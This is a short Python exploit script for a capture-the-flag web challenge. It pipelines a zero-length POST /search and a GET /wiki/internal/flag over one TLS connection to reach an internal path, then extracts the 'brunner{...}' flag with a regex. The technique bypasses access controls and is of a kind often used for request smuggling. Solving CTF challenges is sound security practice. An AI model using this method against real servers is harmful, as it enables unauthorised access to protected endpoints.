import socket, ssl

host = "welcome-aboard-3fddd24931caabcd-global.challs.brunnerne.xyz"

req = (
    f"POST /search HTTP/1.1\r\n"
    f"Host: {host}:1337\r\n"
    "Content-Length: 0\r\n"
    "Connection: keep-alive\r\n"
    "\r\n"
    f"GET /wiki/internal/flag HTTP/1.1\r\n"
    f"Host: {host}:1337\r\n"
    "Connection: close\r\n"
    "\r\n"
).encode()

ctx = ssl.create_default_context()
s = ctx.wrap_socket(socket.create_connection((host, 1337)),
                    server_hostname=host)
s.sendall(req)
s.settimeout(5)

data = b""
while True:
    try:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
    except socket.timeout:
        break

text = data.decode(errors="replace")
print(text)

import re
m = re.search(r"brunner\{[^}]+\}", text)
if m:
    print("FLAG:", m.group())